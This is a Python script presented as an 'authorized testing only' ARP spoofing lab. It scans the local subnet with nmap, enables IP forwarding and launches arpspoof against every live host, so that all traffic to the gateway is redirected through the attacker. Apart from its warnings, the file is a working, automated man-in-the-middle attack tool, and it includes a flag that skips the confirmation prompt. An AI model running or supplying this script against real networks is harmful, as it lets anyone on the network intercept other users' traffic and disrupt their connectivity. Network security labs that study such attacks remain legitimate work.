#!/usr/bin/env python3
"""
Educational ARP spoof lab (AUTHORIZED TESTING ONLY).

Flow:
  1) Scan a subnet with nmap (-sn) to discover live hosts.
  2) Pick targets (all live IPs except your IP and optionally gateway).
  3) Run `sudo arpspoof -i <iface> -t <target_ip> <gateway_ip>` for each target (separate processes).

IMPORTANT:
- Use ONLY on networks you own or have explicit written permission to test.
- ARP spoofing can disrupt connectivity and may be illegal without authorization.
- Requires: nmap, dsniff (arpspoof), root/sudo.
"""
from __future__ import annotations

import argparse
import ipaddress
import os
import shlex
import shutil
import signal
import subprocess
import sys
import time
import xml.etree.ElementTree as ET
from dataclasses import dataclass


@dataclass
class Host:
    ip: str
    mac: str = ""
    vendor: str = ""
    hostname: str = ""


def die(msg: str, code: int = 1) -> None:
    print(f"Error: {msg}", file=sys.stderr)
    sys.exit(code)


def run_cmd(cmd: list[str], timeout: int | None = None) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)


def detect_default_iface_and_gw() -> tuple[str | None, str | None]:
    iface = None
    gw = None
    try:
        out = subprocess.check_output(["ip", "route", "show", "default"], text=True, stderr=subprocess.DEVNULL)
        # e.g. default via 192.168.1.1 dev wlan0 proto ...
        parts = out.split()
        if "via" in parts:
            gw = parts[parts.index("via") + 1]
        if "dev" in parts:
            iface = parts[parts.index("dev") + 1]
    except Exception:
        pass
    return iface, gw


def detect_local_ip(iface: str | None) -> str | None:
    try:
        if iface:
            out = subprocess.check_output(["ip", "-4", "-o", "addr", "show", "dev", iface], text=True, stderr=subprocess.DEVNULL)
        else:
            out = subprocess.check_output(["ip", "-4", "-o", "addr", "show"], text=True, stderr=subprocess.DEVNULL)
        for line in out.splitlines():
            parts = line.split()
            # ... inet 192.168.1.10/24 ...
            if "inet" in parts:
                idx = parts.index("inet")
                cidr = parts[idx + 1]
                ip = cidr.split("/")[0]
                if ip != "127.0.0.1":
                    return ip
    except Exception:
        pass
    return None


def detect_subnet(iface: str | None) -> str | None:
    try:
        if iface:
            out = subprocess.check_output(["ip", "-4", "-o", "addr", "show", "dev", iface], text=True, stderr=subprocess.DEVNULL)
        else:
            out = subprocess.check_output(["ip", "-4", "-o", "addr", "show"], text=True, stderr=subprocess.DEVNULL)
    except Exception:
        return None
    for line in out.splitlines():
        parts = line.split()
        if "inet" in parts:
            idx = parts.index("inet")
            cidr = parts[idx + 1]
            try:
                net = ipaddress.ip_network(cidr, strict=False)
                if str(net.network_address) != "127.0.0.0":
                    return str(net)
            except Exception:
                continue
    return None


def nmap_discover(target: str, timeout: int) -> list[Host]:
    if shutil.which("nmap") is None:
        die("nmap not found. Install nmap first.")
    cmd = ["nmap", "-sn", "-oX", "-", target]
    try:
        res = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    except subprocess.TimeoutExpired:
        die("nmap scan timed out.")
    if res.returncode != 0:
        die(res.stderr.strip() or "nmap scan failed.")
    return parse_nmap_xml(res.stdout)


def parse_nmap_xml(xml_text: str) -> list[Host]:
    hosts: list[Host] = []
    root = ET.fromstring(xml_text)
    for host in root.findall("host"):
        status = host.find("status")
        if status is None or status.get("state") != "up":
            continue
        ip = mac = vendor = name = ""
        for addr in host.findall("address"):
            kind = addr.get("addrtype")
            if kind == "ipv4" and not ip:
                ip = addr.get("addr", "")
            elif kind == "mac" and not mac:
                mac = addr.get("addr", "")
                vendor = addr.get("vendor", "")
        hostnames = host.find("hostnames")
        if hostnames is not None:
            for entry in hostnames.findall("hostname"):
                if entry.get("name"):
                    name = entry.get("name")
                    break
        if ip:
            hosts.append(Host(ip=ip, mac=mac, vendor=vendor, hostname=name))
    hosts.sort(key=lambda h: ipaddress.ip_address(h.ip))
    return hosts


def ensure_tools() -> None:
    if shutil.which("arpspoof") is None:
        die("arpspoof not found. Install dsniff (e.g. sudo apt install dsniff).")
    if shutil.which("nmap") is None:
        die("nmap not found. Install nmap.")


def main() -> int:
    parser = argparse.ArgumentParser(
        description="AUTO ARP spoof lab: nmap scan -> spoof all discovered hosts (AUTHORIZED LABS ONLY).",
        epilog="Example: sudo python3 auto_arp_spoof_lab.py --iface wlan0 --gateway 192.168.1.1 --my-ip 192.168.1.50",
    )
    parser.add_argument("--iface", help="Network interface (e.g. wlan0)")
    parser.add_argument("--gateway", help="Gateway IP (router)")
    parser.add_argument("--my-ip", help="Your own IP (will be excluded from targets)")
    parser.add_argument("--target", help="Subnet/CIDR to scan (default: auto-detect)")
    parser.add_argument("--timeout", type=int, default=120, help="nmap timeout seconds")
    parser.add_argument("--include-gateway", action="store_true", help="Also spoof the gateway target entry (usually not desired)")
    parser.add_argument("--yes", action="store_true", help="Skip confirmation prompt")
    args = parser.parse_args()

    print("=" * 60)
    print("AUTHORIZED TESTING ONLY - Educational lab use.")
    print("You are responsible for complying with laws and policies.")
    print("=" * 60)

    ensure_tools()

    iface = args.iface
    gateway = args.gateway
    my_ip = args.my_ip

    di_iface, di_gw = detect_default_iface_and_gw()
    if not iface:
        iface = di_iface
    if not gateway:
        gateway = di_gw
    if not my_ip:
        my_ip = detect_local_ip(iface)

    subnet = args.target or detect_subnet(iface)

    print(f"\n[config] iface={iface or 'UNKNOWN'} gateway={gateway or 'UNKNOWN'} my_ip={my_ip or 'UNKNOWN'} subnet={subnet or 'UNKNOWN'}")

    if not iface:
        die("Could not detect interface. Pass --iface.")
    if not gateway:
        die("Could not detect gateway. Pass --gateway.")
    if not subnet:
        die("Could not detect subnet. Pass --target (e.g. 192.168.1.0/24).")

    # Enable IP forwarding (so you can relay packets; optional but common in MITM lab)
    print("\n[step] Enabling IPv4 forwarding (/proc/sys/net/ipv4/ip_forward=1)")
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
            f.write("1\n")
    except PermissionError:
        die("Need root to write /proc/sys/net/ipv4/ip_forward. Run with sudo.")
    except Exception as e:
        print(f"Warning: could not set ip_forward: {e}", file=sys.stderr)

    print(f"\n[step] Scanning subnet {subnet} with nmap (-sn)...")
    hosts = nmap_discover(subnet, args.timeout)
    if not hosts:
        die("No live hosts found.")

    # Build target list
    targets: list[Host] = []
    for h in hosts:
        if my_ip and h.ip == my_ip:
            continue
        if (not args.include_gateway) and gateway and h.ip == gateway:
            continue
        targets.append(h)

    print("\n[discovered live hosts]")
    for h in hosts:
        tag = []
        if my_ip and h.ip == my_ip:
            tag.append("YOU")
        if gateway and h.ip == gateway:
            tag.append("GATEWAY")
        suffix = f" ({', '.join(tag)})" if tag else ""
        print(f"  - {h.ip}  mac={h.mac or 'n/a'}  vendor={h.vendor or 'n/a'}{suffix}")

    if not targets:
        die("No targets left after exclusions (your IP/gateway). Nothing to spoof.")

    print("\n[targets to ARP-spoof (each will be told: gateway is you)]")
    for h in targets:
        print(f"  - {h.ip}")

    if not args.yes:
        ans = input("\nType 'YES' to start arpspoof processes on these targets: ").strip()
        if ans != "YES":
            print("Aborted.")
            return 0

    # Start arpspoof per target: arpspoof -i <iface> -t <target> <gateway>
    procs: list[subprocess.Popen[str]] = []
    print("\n[step] Starting arpspoof processes...")
    for h in targets:
        cmd = ["arpspoof", "-i", iface, "-t", h.ip, gateway]
        print("  running:", " ".join(shlex.quote(c) for c in cmd))
        try:
            p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True)
            procs.append(p)
        except Exception as e:
            print(f"  failed to start for {h.ip}: {e}", file=sys.stderr)

    if not procs:
        die("No arpspoof processes started.")

    print(f"\n[ok] Started {len(procs)} arpspoof process(es). Press Ctrl+C to stop.")
    try:
        while True:
            # If any process exits early, show stderr snippet
            for i, p in enumerate(procs):
                rc = p.poll()
                if rc is not None:
                    err = ""
                    try:
                        err = (p.stderr.read() if p.stderr else "").strip()
                    except Exception:
                        pass
                    print(f"[warn] arpspoof (pid={p.pid}) exited code={rc}: {err[:200]}", file=sys.stderr)
            time.sleep(1.0)
    except KeyboardInterrupt:
        print("\n[step] Stopping arpspoof processes...")
        for p in procs:
            try:
                p.send_signal(signal.SIGINT)
            except Exception:
                pass
        time.sleep(0.5)
        for p in procs:
            try:
                if p.poll() is None:
                    p.terminate()
            except Exception:
                pass
        print("[done] Stopped.")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
